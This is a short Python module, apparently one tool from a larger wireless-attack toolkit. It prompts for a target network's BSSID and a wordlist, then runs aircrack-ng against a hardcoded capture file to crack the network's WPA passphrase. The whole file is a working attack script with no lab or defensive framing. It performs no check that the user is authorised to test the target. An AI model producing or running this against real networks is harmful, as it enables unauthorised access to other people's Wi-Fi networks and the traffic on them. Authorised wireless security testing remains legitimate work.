# Tool 5: WPA Dictionary Attack
from os.path import exists
from subprocess import run

from pyinputplus import inputFilepath, inputStr

from core import RS, G, R, Y


def dictionary_attack():
  """WPA Dictionary Attack Function"""
  print(f"\n{G}[+] Starting WPA Dictionary Attack...{RS}")

  # Check for target network
  target = inputStr(f"{Y} Enter Target BSSID: {RS}")
  if not target:
    print(f"{R}[!] Target BSSID is required.{RS}")
    return

  # Load wordlist
  wordlist = inputFilepath(f"{Y} Enter Wordlist Path: {RS}")
  if not exists(wordlist):
    print(f"{R}[!] Wordlist not found!{RS}")
    return

  # Prepare attack command (aircrack-ng)
  cmd = ["aircrack-ng", "-a", "2", "-w", wordlist, "-b", target, "capture-01.cap"]
  print(f"{G}[+] Running dictionary attack using {wordlist}...{RS}")

  try:
    run(cmd, check=True)
    print(f"{G}[+] Attack completed. Check 'capture-01.cap'{RS}")
  except Exception as e:
    print(f"{R}[!] ERROR: {e}{RS}")
